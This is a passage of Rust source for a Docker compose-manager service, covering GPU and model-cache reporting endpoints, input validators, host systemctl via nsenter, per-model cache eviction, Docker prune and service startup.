];

/// Substrings identifying the HuggingFace cache volume(s) we enumerate weights
/// from. A subset of CACHE_VOLUME_MARKERS — the HF hub layout (`hub/models--*`)
/// only exists in these.
const HF_VOLUME_MARKERS: &[&str] = &["huggingface_cache", "hugginface_cache"];

/// Whether a string matches docker's volume-name grammar
/// (`[a-zA-Z0-9][a-zA-Z0-9_.-]*`). Used to refuse interpolating an unexpected
/// name (leading `/`, spaces, `:`) into a `-v <name>:/v:ro` mount spec, where
/// it could be reinterpreted as a bind-mount path. Defense-in-depth: docker
/// already enforces this on creation, but we never trust the input verbatim.
fn is_valid_docker_volume_name(name: &str) -> bool {
    let mut chars = name.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphanumeric() => {}
        _ => return false,
    }
    chars.all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '.' || c == '-')
}

/// Subprocess timeout for the read-only host-observability helpers. A hung
/// docker daemon or a wedged nvidia-smi (common with broken GPU drivers) must
/// not pin a request handler forever — bound it like the systemctl/algif paths
/// already do.
const HOST_OBSERVE_CMD_TIMEOUT: Duration = Duration::from_secs(15);

/// Run a program async and return stdout on a zero exit, or None on
/// failure/non-zero exit/timeout. Timeout-bounded (HOST_OBSERVE_CMD_TIMEOUT).
async fn run_bounded(program: &str, args: &[&str]) -> Option<String> {
    let fut = AsyncCommand::new(program).args(args).output();
    match tokio::time::timeout(HOST_OBSERVE_CMD_TIMEOUT, fut).await {
        Ok(Ok(out)) => out
            .status
            .success()
            .then(|| String::from_utf8_lossy(&out.stdout).to_string()),
        Ok(Err(_)) => None,
        Err(_) => {
            warn!(program = program, args = ?args, timeout_secs = HOST_OBSERVE_CMD_TIMEOUT.as_secs(), "host-observe command timed out");
            None
        }
    }
}

/// Run `docker <args>` async and return stdout, or None on failure/non-zero
/// exit/timeout. Mirrors `docker_inspect_output` but keeps empty stdout
/// (callers distinguish "ran, no output" from "failed to run").
async fn docker_stdout(args: &[&str]) -> Option<String> {
    run_bounded("docker", args).await
}

/// Parse the GPU device indices a single container reserves, from its
/// `docker inspect` JSON. Reads both `HostConfig.DeviceRequests[*].DeviceIDs`
/// (the `--gpus`/`device_requests` form) and the `NVIDIA_VISIBLE_DEVICES` env
/// var. Returns the numeric indices found; "all"/"void"/"none" and non-numeric
/// UUID device IDs are ignored (we can only map numeric indices to nvidia-smi).
fn gpu_indices_from_inspect(inspect: &serde_json::Value) -> Vec<u32> {
    let mut indices = Vec::new();
    let mut push = |s: &str| {
        for tok in s.split(',') {
            if let Ok(n) = tok.trim().parse::<u32>() {
                if !indices.contains(&n) {
                    indices.push(n);
                }
            }
        }
    };

    // `docker inspect` returns a top-level array; take the first element.
    let container = inspect.get(0).unwrap_or(inspect);

    if let Some(reqs) = container
        .pointer("/HostConfig/DeviceRequests")
        .and_then(|v| v.as_array())
    {
        for req in reqs {
            if let Some(ids) = req.get("DeviceIDs").and_then(|v| v.as_array()) {
                for id in ids.iter().filter_map(|v| v.as_str()) {
                    push(id);
                }
            }
        }
    }

    if let Some(envs) = container.pointer("/Config/Env").and_then(|v| v.as_array()) {
        for e in envs.iter().filter_map(|v| v.as_str()) {
            if let Some(val) = e.strip_prefix("NVIDIA_VISIBLE_DEVICES=") {
                push(val);
            }
        }
    }

    indices
}

/// Parse `nvidia-smi --query-gpu=index,memory.total,memory.used,utilization.gpu
/// --format=csv,noheader,nounits` output into (index -> (total_mb, used_mb,
/// util_pct)). Lines that don't parse are skipped (best-effort).
fn parse_nvidia_smi(out: &str) -> HashMap<u32, (u64, u64, u32)> {
    let mut map = HashMap::new();
    for line in out.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        let cols: Vec<&str> = line.split(',').map(str::trim).collect();
        if cols.len() != 4 {
            continue;
        }
        if let (Ok(idx), Ok(total), Ok(used), Ok(util)) = (
            cols[0].parse::<u32>(),
            cols[1].parse::<u64>(),
            cols[2].parse::<u64>(),
            cols[3].parse::<u32>(),
        ) {
            map.insert(idx, (total, used, util));
        }
    }
    map
}

const NVIDIA_SMI_ARGS: &[&str] = &[
    "--query-gpu=index,memory.total,memory.used,utilization.gpu",
    "--format=csv,noheader,nounits",
];

/// Best-effort nvidia-smi query. Tries the binary directly first; if that
/// fails (not on PATH inside the container), falls back to entering PID 1's
/// namespaces via the same nsenter pattern the host-systemctl path uses.
/// Returns None when nvidia-smi is unreachable either way — callers then omit
/// the memory/util fields rather than failing.
async fn query_nvidia_smi() -> Option<HashMap<u32, (u64, u64, u32)>> {
    if let Some(out) = docker_smi_direct().await {
        return Some(parse_nvidia_smi(&out));
    }
    if let Some(out) = nvidia_smi_via_nsenter().await {
        return Some(parse_nvidia_smi(&out));
    }
    None
}

async fn docker_smi_direct() -> Option<String> {
    run_bounded("nvidia-smi", NVIDIA_SMI_ARGS).await
}

async fn nvidia_smi_via_nsenter() -> Option<String> {
    let mut args = vec!["-t", "1", "-m", "-u", "-i", "-n", "-p", "--", "nvidia-smi"];
    args.extend_from_slice(NVIDIA_SMI_ARGS);
    run_bounded("nsenter", &args).await
}

/// GET /host/gpu — per-GPU allocation (docker-derived, authoritative) plus
/// best-effort nvidia-smi utilization. Never 500s on a missing nvidia-smi.
async fn host_gpu(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Response {
    if let Err((code, msg)) = verify_bearer_token_raw(&headers, &state.bearer_tokens) {
        return err_response(code, msg);
    }

    // Authoritative source: which container reserves which GPU index.
    // gpu_index -> [container names]. BTreeMap keeps the output index-ordered.
    let mut claims: std::collections::BTreeMap<u32, Vec<String>> = std::collections::BTreeMap::new();

    // docker ps failing (daemon down, permission denied) would silently make
    // every GPU look unclaimed — dangerous for a scheduler reading this as the
    // authoritative claim source. Log it loudly so it isn't mistaken for "free".
    let names: Vec<String> = match docker_stdout(&["ps", "--format", "{{.Names}}"]).await {
        Some(out) => out
            .lines()
            .map(str::trim)
            .filter(|n| !n.is_empty())
            .map(String::from)
            .collect(),
        None => {
            warn!("docker ps failed — GPU claim data is unreliable (all GPUs will appear unclaimed)");
            Vec::new()
        }
    };

    // Batch: inspect all running containers in a single `docker inspect` call
    // to avoid N sequential subprocess invocations. The result is a JSON array
    // whose elements carry `.Name` ("/container") so we can attribute claims.
    if !names.is_empty() {
        let mut args: Vec<&str> = vec!["inspect"];
        args.extend(names.iter().map(String::as_str));
        if let Some(json) = docker_stdout(&args).await {
            if let Ok(serde_json::Value::Array(items)) =
                serde_json::from_str::<serde_json::Value>(&json)
            {
                for item in &items {
                    let name = item
                        .get("Name")
                        .and_then(|v| v.as_str())
                        .map(|n| n.trim_start_matches('/').to_string())
                        .unwrap_or_default();
                    if name.is_empty() {
                        continue;
                    }
                    for idx in gpu_indices_from_inspect(item) {
                        claims.entry(idx).or_default().push(name.clone());
                    }
                }
            }
        }
    }

    // Best-effort utilization/memory; degrade gracefully if nvidia-smi is gone.
    let smi = query_nvidia_smi().await.unwrap_or_default();

    // Union of indices seen via docker claims and via nvidia-smi, so a free GPU
    // (claimed_by empty) still appears, and a claimed GPU shows even if smi is
    // unavailable. BTreeSet dedups and keeps them index-ordered.
    let mut index_set: std::collections::BTreeSet<u32> = claims.keys().copied().collect();
    index_set.extend(smi.keys().copied());
    let all_indices: Vec<u32> = index_set.into_iter().collect();

    let gpus: Vec<GpuInfo> = all_indices
        .into_iter()
        .map(|index| {
            let (memory_total_mb, memory_used_mb, utilization_pct) = match smi.get(&index) {
                Some((t, u, util)) => (Some(*t), Some(*u), Some(*util)),
                None => (None, None, None),
            };
            GpuInfo {
                index,
                memory_total_mb,
                memory_used_mb,
                utilization_pct,
                claimed_by: claims.get(&index).cloned().unwrap_or_default(),
            }
        })
        .collect();

    json_ok(serde_json::json!({ "gpus": gpus }))
}

/// Parse `docker system df -v` (volumes section) into volume-name -> size in
/// bytes. The output has a "Local Volumes space usage:" header, then a table
/// whose first column is the volume name and whose last column is a human size
/// (e.g. "12.3GB"). We key off first/last column rather than header offsets
/// because the header label "VOLUME NAME" is two whitespace tokens but one data
/// column, so positional header matching misaligns. Unparseable sizes yield no
/// entry (size omitted downstream).
fn parse_volume_sizes(df_output: &str) -> HashMap<String, u64> {
    let mut sizes = HashMap::new();
    let mut in_volumes = false;
    let mut seen_header = false;
    for line in df_output.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("Local Volumes space usage") {
            in_volumes = true;
            seen_header = false;
            continue;
        }
        if !in_volumes {
            continue;
        }
        // A blank line or a new "<X> space usage:" header ends the section.
        if trimmed.is_empty() || trimmed.ends_with("space usage:") {
            in_volumes = false;
            continue;
        }
        if !seen_header {
            // Skip the column-header row (the VOLUME NAME / LINKS / SIZE labels).
            seen_header = true;
            continue;
        }
        let cols: Vec<&str> = line.split_whitespace().collect();
        if let (Some(name), Some(size_str)) = (cols.first(), cols.last()) {
            if let Some(bytes) = parse_human_size(size_str) {
                sizes.insert((*name).to_string(), bytes);
            }
        }
    }
    sizes
}

/// Parse a docker human-readable size ("12.3GB", "512MB", "0B", "1.5kB") to
/// bytes. Returns None if unparseable. Uses decimal (1000) units, matching
/// docker's `units.HumanSize`.
fn parse_human_size(s: &str) -> Option<u64> {
    let s = s.trim();
    if s.is_empty() {
        return None;
    }
    let split = s.find(|c: char| c.is_ascii_alphabetic()).unwrap_or(s.len());
    let (num, unit) = s.split_at(split);
    let value: f64 = num.trim().parse().ok()?;
    let mult: f64 = match unit.trim().to_ascii_lowercase().as_str() {
        "" | "b" => 1.0,
        "kb" => 1e3,
        "mb" => 1e6,
        "gb" => 1e9,
        "tb" => 1e12,
        "pb" => 1e15,
        _ => return None,
    };
    Some((value * mult) as u64)
}

/// GET /host/cache — cache volumes (with best-effort sizes) and the model
/// weights present in the HF cache. Strictly read-only; never errors the host.
async fn host_cache(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Response {
    if let Err((code, msg)) = verify_bearer_token_raw(&headers, &state.bearer_tokens) {
        return err_response(code, msg);
    }

    // All volume names, then filter to the cache-marker subset.
    let all_names = docker_stdout(&["volume", "ls", "--format", "{{.Name}}"])
        .await
        .unwrap_or_default();
    let cache_names: Vec<String> = all_names
        .lines()
        .map(str::trim)
        .filter(|n| !n.is_empty())
        .filter(|n| CACHE_VOLUME_MARKERS.iter().any(|m| n.contains(m)))
        // Refuse names that don't match docker's grammar — they'd later be
        // interpolated into a `-v <name>:/v:ro` mount spec.
        .filter(|n| {
            is_valid_docker_volume_name(n) || {
                warn!(volume = %n, "skipping cache volume with unexpected name");
                false
            }
        })
        .map(String::from)
        .collect();

    // Best-effort per-volume sizes from `docker system df -v`.
    let sizes = match docker_stdout(&["system", "df", "-v"]).await {
        Some(out) => parse_volume_sizes(&out),
        None => HashMap::new(),
    };

    let volumes: Vec<CacheVolume> = cache_names
        .iter()
        .map(|name| CacheVolume {
            name: name.clone(),
            size_bytes: sizes.get(name).copied(),
        })
        .collect();

    // Enumerate model weights (`models--*`) in the HF cache volume(s) via a
    // throwaway read-only container. Each `ls` is best-effort. BTreeSet dedups
    // across volumes and keeps the output sorted. Names are already validated
    // against docker's grammar above, so the mount spec is safe to build.
    let mut weight_set: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
    for name in cache_names
        .iter()
        .filter(|n| HF_VOLUME_MARKERS.iter().any(|m| n.contains(m)))
    {
        let mount = format!("{}:/v:ro", name);
        if let Some(out) =
            docker_stdout(&["run", "--rm", "-v", &mount, "alpine", "ls", "/v/hub"]).await
        {
            for entry in out.lines().map(str::trim) {
                if entry.starts_with("models--") {
                    weight_set.insert(entry.to_string());
                }
            }
        }
    }
    let weights: Vec<String> = weight_set.into_iter().collect();

    json_ok(serde_json::json!(HostCacheResponse { volumes, weights }))
}

// --- Shell Commands ---

fn run_command(program: &str, args: &[&str]) -> Result<String> {
    let output = Command::new(program)
        .args(args)
        .output()
        .with_context(|| format!("Failed to execute: {} {}", program, args.join(" ")))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        let stdout = String::from_utf8_lossy(&output.stdout);
        return Err(anyhow!(
            "{} {} failed (exit {}):\nstderr: {}\nstdout: {}",
            program,
            args.join(" "),
            output.status.code().map(|c| c.to_string()).unwrap_or("signal".into()),
            stderr,
            stdout
        ));
    }

    Ok(String::from_utf8_lossy(&output.stdout).to_string())
}

/// Async counterpart to `run_command` (uses tokio's `AsyncCommand` so it never
/// blocks a worker thread). Same success/error contract.
async fn run_command_async(program: &str, args: &[&str]) -> Result<String> {
    let output = AsyncCommand::new(program)
        .args(args)
        .output()
        .await
        .with_context(|| format!("Failed to execute: {} {}", program, args.join(" ")))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        let stdout = String::from_utf8_lossy(&output.stdout);
        return Err(anyhow!(
            "{} {} failed (exit {}):\nstderr: {}\nstdout: {}",
            program,
            args.join(" "),
            output.status.code().map(|c| c.to_string()).unwrap_or("signal".into()),
            stderr,
            stdout
        ));
    }

    Ok(String::from_utf8_lossy(&output.stdout).to_string())
}

/// Run `docker <args>` and return trimmed stdout, or None on failure/empty.
async fn docker_inspect_output(args: &[&str]) -> Option<String> {
    let out = AsyncCommand::new("docker").args(args).output().await.ok()?;
    if !out.status.success() {
        return None;
    }
    let s = String::from_utf8_lossy(&out.stdout).trim().to_string();
    (!s.is_empty()).then_some(s)
}

/// Best-effort digest of the image THIS compose-manager is running, read from
/// its own container (`compose-manager`) via the mounted docker socket.
///
/// Prefers `.Config.Image`, which the launcher pins to `repo@sha256:…` (and the
/// Ansible template likewise pins by digest); for a tag-based local run it
/// falls back to the image's first `RepoDigests` entry. Returns None if it
/// can't be resolved — startup still proceeds.
async fn current_image_digest() -> Option<String> {
    let config_image =
        docker_inspect_output(&["inspect", "compose-manager", "--format", "{{.Config.Image}}"])
            .await?;
    if config_image.contains("@sha256:") {
        return Some(config_image);
    }
    // Tag-based reference (local dev): resolve the image's first repo digest.
    docker_inspect_output(&[
        "image",
        "inspect",
        &config_image,
        "--format",
        "{{range .RepoDigests}}{{println .}}{{end}}",
    ])
    .await
    .and_then(|s| s.lines().map(str::trim).find(|l| l.contains("@sha256:")).map(String::from))
}

fn docker_compose_command(work_dir: &Path, args: &[&str], file: &str, env_files: &[String], services: &[String], project: &str) -> Command {
    let mut cmd = Command::new("docker");
    // The caller resolves/validates the project. Always pin it explicitly so
    // neither a leaked environment variable nor YAML name changes log scope.
    cmd.args(["compose", "-p", project, "-f", file]);
    for env_file in env_files {
        cmd.args(["--env-file", env_file]);
    }
    cmd.args(args);
    if !services.is_empty() {
        cmd.arg("--");
    }
    for service in services {
        cmd.arg(service);
    }
    cmd.current_dir(work_dir);
    cmd
}

fn run_docker_compose(work_dir: &Path, args: &[&str], file: &str, env_files: &[String], services: &[String], project: &str) -> Result<String> {
    info!(command = "docker compose", file = file, project = project, args = ?args, env_files = ?env_files, services = ?services, work_dir = %work_dir.display(), "Running command");
    let output = docker_compose_command(work_dir, args, file, env_files, services, project)
        .output()
        .with_context(|| format!(
            "Failed to execute: docker compose -f {} {} (work_dir: {})",
            file, args.join(" "), work_dir.display()
        ))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        let stdout = String::from_utf8_lossy(&output.stdout);
        error!(file = file, args = ?args, exit_code = output.status.code(), %stderr, "Command failed");
        return Err(anyhow!(
            "docker compose failed (exit {}):\nstderr: {}\nstdout: {}",
            output.status.code().map(|c| c.to_string()).unwrap_or("signal".into()),
            stderr,
            stdout
        ));
    }

    info!(command = "docker compose", file = file, args = ?args, "Command completed successfully");
    Ok(String::from_utf8_lossy(&output.stdout).to_string())
}

// Runs `systemctl <action> <unit>` against the CVM host's PID 1 systemd by
// entering its mount/UTS/IPC/PID/network namespaces via nsenter. Requires the
// container to be started with `pid: host` and CAP_SYS_ADMIN.
//
// Returns Err only on infrastructure failure (nsenter missing, capability
// denied, timeout). A non-zero systemctl exit is a *successful* invocation
// reported as `success: false` in the result so callers can decide what to
// do with the exit code (status uses it, start/stop/restart map it to 500).
async fn run_host_systemctl(action: &str, unit: &str) -> Result<SystemctlOutput> {
    info!(
        command = "nsenter ... systemctl",
        action = action,
        unit = unit,
        timeout_secs = SYSTEMCTL_TIMEOUT.as_secs(),
        "Running host systemctl"
    );

    let invocation = AsyncCommand::new("nsenter")
        .args(["-t", "1", "-m", "-u", "-i", "-n", "-p", "--", "systemctl", action, unit])
        .output();

    let output = match tokio::time::timeout(SYSTEMCTL_TIMEOUT, invocation).await {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => {
            return Err(anyhow!(e).context(format!(
                "Failed to execute: nsenter -t 1 -m -u -i -n -p -- systemctl {} {}",
                action, unit
            )));
        }
        Err(_) => {
            return Err(anyhow!(
                "nsenter ... systemctl {} {} timed out after {}s",
                action,
                unit,
                SYSTEMCTL_TIMEOUT.as_secs()
            ));
        }
    };

    Ok(SystemctlOutput {
        stdout: String::from_utf8_lossy(&output.stdout).to_string(),
        stderr: String::from_utf8_lossy(&output.stderr).to_string(),
        exit_code: output.status.code(),
        success: output.status.success(),
    })
}

// --- Selective per-model cache eviction (POST /docker/evict) ---

/// Map an HF repo id (`org/repo`) to its on-disk hub directory name
/// (`models--org--repo`), mirroring the `cleanup-hf-model.yaml` fleet pattern.
/// Returns Err for ids that would escape the hub dir (path traversal / empty).
fn model_to_hub_dir(model: &str) -> Result<String, String> {
    let model = model.trim();
    if model.is_empty() {
        return Err("model must not be empty".into());
    }
    // Strict allowlist. HF repo ids are `org/repo` (occasionally a bare `repo`)
    // and each path component is drawn from `[A-Za-z0-9._-]`. Enforcing this is
    // the primary defense: the resulting dir name is interpolated into an
    // `alpine sh -c` script, so the charset MUST exclude shell metacharacters
    // (`$ ` ; & | ( ) " ' < > \ * ? newline …`) and path-traversal sequences.
    if model.contains("..")
        || model.starts_with('/')
        || model.ends_with('/')
        || model.contains("//")
    {
        return Err(format!("invalid model id (path traversal): '{model}'"));
    }
    let allowed = |c: char| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/');
    if !model.chars().all(allowed) {
        return Err(format!(
            "invalid model id '{model}': only [A-Za-z0-9._/-] are allowed"
        ));
    }
    Ok(format!("models--{}", model.replace('/', "--")))
}

/// Validate a Docker NAMED volume reference for `evict`. A name like `/`,
/// `/etc`, or `../x` would, when used as a `-v <src>:/c` mount source, bind a
/// HOST path into the throwaway container where `rm -rf` then runs — so reject
/// anything that isn't a plain named volume `[A-Za-z0-9_.-]+`. Callers still
/// cross-check against `docker volume ls` (autodetected names always do; an
/// explicit override is validated here before use).
fn validate_volume_name(volume: &str) -> Result<(), String> {
    if volume.is_empty() {
        return Err("cache_volume must not be empty".into());
    }
    let ok = volume.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-'));
    if !ok {
        return Err(format!(
            "invalid cache_volume '{volume}': must be a Docker named volume ([A-Za-z0-9_.-]), not a host path"
        ));
    }
    Ok(())
}

/// Candidate names (in priority order) for the shared HuggingFace cache volume.
/// The name drifts across the fleet: the correct `huggingface_cache`, the known
/// typo `hugginface_cache`, and either form prefixed by a compose project (e.g.
/// `small-models_hugginface_cache`). We pick the one that actually exists.
const HF_VOLUME_BASENAMES: &[&str] = &["huggingface_cache", "hugginface_cache"];

/// List all docker volume names on the host.
async fn list_docker_volumes() -> Result<Vec<String>> {
    let out = run_command_async("docker", &["volume", "ls", "--format", "{{.Name}}"]).await?;
    Ok(out.lines().map(str::trim).filter(|l| !l.is_empty()).map(String::from).collect())
}

/// Resolve the HuggingFace cache volume that actually exists on this host.
///
/// Prefers an exact basename match (`huggingface_cache`/`hugginface_cache`),
/// then any project-prefixed form (`<project>_<basename>`). Returns a clear
/// error listing what was searched if none is present.
fn resolve_hf_cache_volume(volumes: &[String]) -> Result<String, String> {
    // Exact, un-prefixed match wins.
    for base in HF_VOLUME_BASENAMES {
        if volumes.iter().any(|v| v == base) {
            return Ok((*base).to_string());
        }
    }
    // Otherwise the first project-prefixed form (`<project>_<basename>`).
    for base in HF_VOLUME_BASENAMES {
        let suffix = format!("_{base}");
        if let Some(v) = volumes.iter().find(|v| v.ends_with(&suffix)) {
            return Ok(v.clone());
        }
    }
    Err(format!(
        "no HuggingFace cache volume found on host (looked for {} and any `<project>_*` form)",
        HF_VOLUME_BASENAMES.join(", ")
    ))
}

/// Detect whether a RUNNING container is actively serving `model` (the HF
/// checkpoint `org/repo`). We inspect each running container's full command
/// args AND environment for an exact token match — covering both the engine
/// `--model-path <org/repo>` / `--model <org/repo>` flag and a `MODEL_NAME` /
/// `*=org/repo` env var. Returns the matching container names.
async fn containers_serving_model(model: &str) -> Result<Vec<String>> {
    let ids = run_command_async("docker", &["ps", "-q"]).await?;
    let ids: Vec<&str> = ids.lines().map(str::trim).filter(|l| !l.is_empty()).collect();
    if ids.is_empty() {
        return Ok(vec![]);
    }

    // One `docker inspect` over ALL running ids (avoids an N+1 subprocess
    // storm). It emits a JSON array; .Args = argv after the entrypoint,
    // .Config.Cmd covers the (rare) case where the model flag lives in Cmd,
    // .Config.Env = env, .Name = container name (leading '/').
    let mut args: Vec<&str> = vec!["inspect"];
    args.extend(ids.iter().copied());
    let raw = run_command_async("docker", &args).await?;
    serving_containers_from_inspect(&raw, model)
}

/// Deserialize a field that may be missing or an explicit JSON `null` into
/// its `Default` value.
fn deserialize_null_default<'de, D, T>(deserializer: D) -> std::result::Result<T, D::Error>
where
    D: serde::Deserializer<'de>,
    T: Default + Deserialize<'de>,
{
    Ok(Option::<T>::deserialize(deserializer)?.unwrap_or_default())
}

/// Parse the JSON array printed by `docker inspect` and return the names of
/// the containers that serve `model`. Missing or `null` argv/env fields are
/// treated as empty; invalid JSON is an error.
fn serving_containers_from_inspect(raw: &str, model: &str) -> Result<Vec<String>> {
    #[derive(Deserialize)]
    struct ContainerConfig {
        #[serde(default, rename = "Cmd", deserialize_with = "deserialize_null_default")]
        cmd: Vec<String>,
        #[serde(default, rename = "Env", deserialize_with = "deserialize_null_default")]
        env: Vec<String>,
    }
    #[derive(Deserialize)]
    struct Inspected {
        #[serde(
            default,
            rename = "Name",
            deserialize_with = "deserialize_null_default"
        )]
        name: String,
        #[serde(
            default,
            rename = "Args",
            deserialize_with = "deserialize_null_default"
        )]
        args: Vec<String>,
        #[serde(default, rename = "Config")]
        config: Option<ContainerConfig>,
    }

    let inspected: Vec<Inspected> =
        serde_json::from_str(raw).with_context(|| "failed to parse `docker inspect` output")?;

    let mut matches = Vec::new();
    for c in inspected {
        let (cmd, env) = c
            .config
            .map(|cfg| (cfg.cmd, cfg.env))
            .unwrap_or_default();
        if argv_serves_model(&c.args, model)
            || argv_serves_model(&cmd, model)
            || env_serves_model(&env, model)
        {
            matches.push(c.name.trim_start_matches('/').to_string());
        }
    }
    Ok(matches)
}

/// True if argv carries the checkpoint as a value to a model-path flag
/// (`--model-path org/repo`, `--model org/repo`, or the `=` form). Compares the
/// whole token so `org/repo` never matches `org/repo-other`.
fn argv_serves_model(argv: &[String], model: &str) -> bool {
    const FLAGS: &[&str] = &["--model-path", "--model"];
    let mut prev: Option<&str> = None;
    for tok in argv {
        if let Some(flag) = prev.take() {
            if FLAGS.contains(&flag) && tok == model {
                return true;
            }
        }
        if let Some((flag, val)) = tok.split_once('=') {
            if FLAGS.contains(&flag) && val == model {
                return true;
            }
        }
        prev = Some(tok.as_str());
    }
    false
}

/// True if any env var's VALUE is exactly `model` (e.g. `MODEL_NAME=org/repo`,
/// `MODEL_PATH=org/repo`). Matches the value, not a substring, so unrelated
/// vars that merely contain the string don't trip the guard.
fn env_serves_model(env: &[String], model: &str) -> bool {
    env.iter().any(|kv| matches!(kv.split_once('='), Some((_, v)) if v == model))
}

/// Outcome of a single subtree eviction.
struct EvictOutcome {
    /// Whether the path existed before removal.
    existed: bool,
    /// Pre-removal size in bytes (best-effort; 0 if it couldn't be measured).
    freed_bytes: u64,
}

/// Remove a single subtree (relative to the cache volume root) via a throwaway
/// alpine container — never touches anything outside `/c/<rel>`.
///
/// The target path is passed as a SEPARATE argv element (`sh -c <script> sh
/// "$1"`), never interpolated into the script body, so a `rel` value can't
/// break out of the shell quoting. Returns whether the path existed and the
/// best-effort freed size. Async to avoid blocking the tokio worker.
async fn evict_subtree(volume: &str, rel: &str) -> Result<EvictOutcome> {
    let mount = format!("{volume}:/c");
    let target = format!("/c/{rel}");
    // Fixed script; the target arrives as positional $1. `du -sb` => "<bytes>\t<path>".
    // First line "1"/"0" reports existence; second line reports bytes.
    let script = "set -eu; T=\"$1\"; \
         if [ ! -e \"$T\" ]; then echo 0; echo 0; exit 0; fi; \
         SZ=$(du -sb \"$T\" 2>/dev/null | cut -f1 || echo 0); \
         rm -rf \"$T\"; \
         echo 1; echo \"${SZ:-0}\"";
    let out = run_command_async(
        "docker",
        &["run", "--rm", "-v", &mount, "alpine:3.20", "sh", "-c", script, "sh", &target],
    )
    .await?;
    let mut lines = out.lines().map(str::trim).filter(|l| !l.is_empty());
    let existed = lines.next() == Some("1");
    let freed_bytes = lines.next().and_then(|l| l.parse::<u64>().ok()).unwrap_or(0);
    Ok(EvictOutcome { existed, freed_bytes })
}

/// Best-effort compile/kernel cache subdirs for a model. These caches
/// (torchinductor/triton/deep_gemm) are keyed by hashes, NOT by model id, so a
/// model's compile cache is NOT cleanly identifiable on disk. We therefore do
/// NOT touch them by default; this returns the model-named hub subdir under any
/// such cache root that DOES carry the model name, if one exists. In practice
/// it usually returns nothing — "cache" eviction is documented as best-effort.
fn model_cache_rels(hub_dir: &str) -> Vec<String> {
    // Some setups stash per-model artifacts under a model-named directory; cover
    // the few that are cleanly identifiable. Hash-keyed caches are intentionally
    // excluded (not attributable to a single model without unsafe heuristics).
    vec![
        format!("torchinductor/{hub_dir}"),
        format!("triton/{hub_dir}"),
    ]
}

fn run_docker_prune(volumes: bool, images: bool, containers: bool) -> Result<String> {
    let mut output_text = String::new();

    if containers {
        info!(command = "docker container prune", "Running command");
        let result = run_command("docker", &["container", "prune", "-f"])?;
        info!(command = "docker container prune", "Command completed successfully");
        output_text.push_str(&result);
    }

    if volumes {
        info!(command = "docker volume prune", "Running command");
        let result = run_command("docker", &["volume", "prune", "-f"])?;
        info!(command = "docker volume prune", "Command completed successfully");
        output_text.push_str(&result);
    }

    if images {
        info!(command = "docker image prune", "Running command");
        let result = run_command("docker", &["image", "prune", "-af"])?;
        info!(command = "docker image prune", "Command completed successfully");
        output_text.push_str(&result);
    }

    Ok(output_text)
}

// --- Main ---

fn parse_github_url(url: &str) -> Result<(String, String)> {
    let url = url.trim_end_matches('/').trim_end_matches(".git");
    let parts: Vec<&str> = url.split('/').collect();
    if parts.len() < 2 {
        return Err(anyhow!("Invalid GitHub URL format"));
    }
    Ok((parts[parts.len() - 2].to_string(), parts[parts.len() - 1].to_string()))
}

#[tokio::main]
async fn main() -> Result<()> {
    // ANSI off: logs go to Docker/Datadog, not a TTY — escape codes garble them.
    tracing_subscriber::fmt()
        .with_ansi(false)
        .with_env_filter(
            tracing_subscriber::EnvFilter::try_from_default_env()
                .unwrap_or_else(|_| tracing_subscriber::EnvFilter::new("info")),
        )
        .init();

    let github_repo = std::env::var("GITHUB_REPO")
        .context("GITHUB_REPO environment variable is required")?;
    let bearer_token_raw = std::env::var("BEARER_TOKEN")
        .context("BEARER_TOKEN environment variable is required")?;
    let bearer_tokens = parse_bearer_tokens(&bearer_token_raw)
        .context("BEARER_TOKEN")?;
    // Never log token values — only how many are configured.
    info!(token_count = bearer_tokens.len(), "Loaded bearer token(s)");
    let work_dir = std::env::var("WORK_DIR")
        .unwrap_or_else(|_| "/app/work".to_string());
    let min_tag_age_hours: i64 = std::env::var("MIN_TAG_AGE_HOURS")
        .unwrap_or_else(|_| "48".to_string())
        .parse()
        .context("MIN_TAG_AGE_HOURS must be a valid integer")?;

    let env_files: Vec<String> = std::env::var("ENV_FILES")
        .unwrap_or_default()
        .split(',')
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect();

    let slack_webhook_url = std::env::var("SLACK_WEBHOOK_URL")
        .ok()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty());
    let instance_label = std::env::var("INSTANCE_LABEL").unwrap_or_default();
    info!(
        slack_notifications = slack_webhook_url.is_some(),
        instance_label = %instance_label,
        "Slack notification config"
    );

    let (github_owner, github_repo_name) = parse_github_url(&github_repo)?;

    // Apply CVE-2026-31431 (Copy Fail) mitigation on the CVM host kernel.
    // Idempotent: /run/modprobe.d is tmpfs, so this must re-run on every
    // compose-manager start (which is also every CVM reboot). Best-effort —
    // failure is logged but does NOT block compose-manager startup, since
    // dropping the API entirely would be worse than leaving the kernel
    // mitigation unapplied (operators can re-trigger via the admin route).
    match apply_algif_blacklist_on_host().await {
        Ok(out) if out.success => {
            info!(
                output = %out.combined(),
                "Applied algif_aead kernel blacklist on host"
            );
        }
        Ok(out) => {
            error!(
                stdout = %out.stdout,
                stderr = %out.stderr,
                "algif blacklist script exited non-zero; module may still be loadable"
            );
        }
        Err(e) => {
            error!(
                error = %e,
                "Failed to apply algif blacklist on host; module may still be loadable"
            );
        }
    }

    let work_dir = PathBuf::from(work_dir);
    tokio::fs::create_dir_all(&work_dir).await
        .with_context(|| format!("Failed to create WORK_DIR: {}", work_dir.display()))?;
    let initial_actions = load_actions_from_disk(&work_dir);
    if !initial_actions.is_empty() {
        info!(count = initial_actions.len(), "Loaded action log from disk");
    }

    // Restore the last *successful* deploy (tag/file/commit) from deployed.json.
    // These fields live only in memory for the life of the process, so without
    // this a container restart — most commonly a launcher hot-swap — would blank
    // the tag/file the dashboard shows (via /version) until the next deploy, even
    // though the same stack is still running. deployed.json is written only when a
    // compose_up stream completes successfully, so a failed attempt can't surface
    // here as the deployed version.
